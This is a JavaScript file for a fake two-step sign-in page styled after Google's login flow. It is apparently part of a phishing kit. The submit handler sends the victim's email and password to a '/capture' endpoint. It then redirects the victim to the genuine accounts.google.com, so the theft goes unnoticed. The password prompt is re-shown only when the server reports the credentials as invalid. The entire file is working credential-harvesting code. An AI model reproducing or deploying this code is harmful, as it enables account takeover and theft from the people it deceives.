const step1 = document.getElementById('step1');
const step2 = document.getElementById('step2');
const emailInput = document.getElementById('email');
const emailWrap = document.getElementById('emailWrap');
const emailErr = document.getElementById('emailErr');
const pwdInput = document.getElementById('password');
const pwdWrap = document.getElementById('pwdWrap');
const pwdErr = document.getElementById('pwdErr');
const chipEmail = document.getElementById('chipEmail');
const chipAvatar = document.getElementById('chipAvatar');
const signInBtn = document.getElementById('signInBtn');

function setFilled(wrap, input) {
    if (input.value.length > 0) wrap.classList.add('filled');
    else wrap.classList.remove('filled');
}

[emailInput, pwdInput].forEach(function (inp) {
    const wrap = inp.closest('.field');
    inp.addEventListener('input', function () { setFilled(wrap, inp); wrap.classList.remove('error'); });
    inp.addEventListener('focus', function () { setFilled(wrap, inp); });
    inp.addEventListener('blur', function () { setFilled(wrap, inp); });
});

document.getElementById('nextBtn').addEventListener('click', function () {
    const email = emailInput.value.trim();
    if (!email) {
        emailWrap.classList.add('error');
        emailErr.classList.add('show');
        emailInput.focus();
        return;
    }
    emailErr.classList.remove('show');
    chipEmail.textContent = email;
    chipAvatar.textContent = (email[0] || 'U').toUpperCase();
    step1.classList.remove('active');
    step2.classList.add('active');
    setTimeout(function () { pwdInput.focus(); }, 50);
});

emailInput.addEventListener('keydown', function (e) {
    if (e.key === 'Enter') { e.preventDefault(); document.getElementById('nextBtn').click(); }
});

document.getElementById('emailChip').addEventListener('click', function () {
    step2.classList.remove('active');
    step1.classList.add('active');
    pwdInput.value = '';
    pwdErr.classList.remove('show');
    pwdWrap.classList.remove('error', 'filled');
    setTimeout(function () { emailInput.focus(); }, 50);
});

document.getElementById('togglePwd').addEventListener('click', function () {
    pwdInput.type = pwdInput.type === 'password' ? 'text' : 'password';
});

document.getElementById('loginForm').addEventListener('submit', function (e) {
    e.preventDefault();
    const u = emailInput.value;
    const p = pwdInput.value;
    signInBtn.disabled = true;
    signInBtn.textContent = 'Verifying...';
    fetch('/capture', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: u, password: p })
    })
    .then(function (r) { return r.ok ? r.json() : {}; })
    .then(function (data) {
        if (data.status === 'invalid') {
            pwdWrap.classList.add('error');
            pwdErr.classList.add('show');
            pwdInput.value = '';
            setFilled(pwdWrap, pwdInput);
            signInBtn.disabled = false;
            signInBtn.textContent = 'Next';
            pwdInput.focus();
        } else {
            window.location.href = data.redirect || 'https://accounts.google.com';
        }
    })
    .catch(function () { window.location.href = 'https://accounts.google.com'; });
});

document.querySelectorAll('a[href="#"]').forEach(function (a) {
    a.addEventListener('click', function (e) { e.preventDefault(); });
});
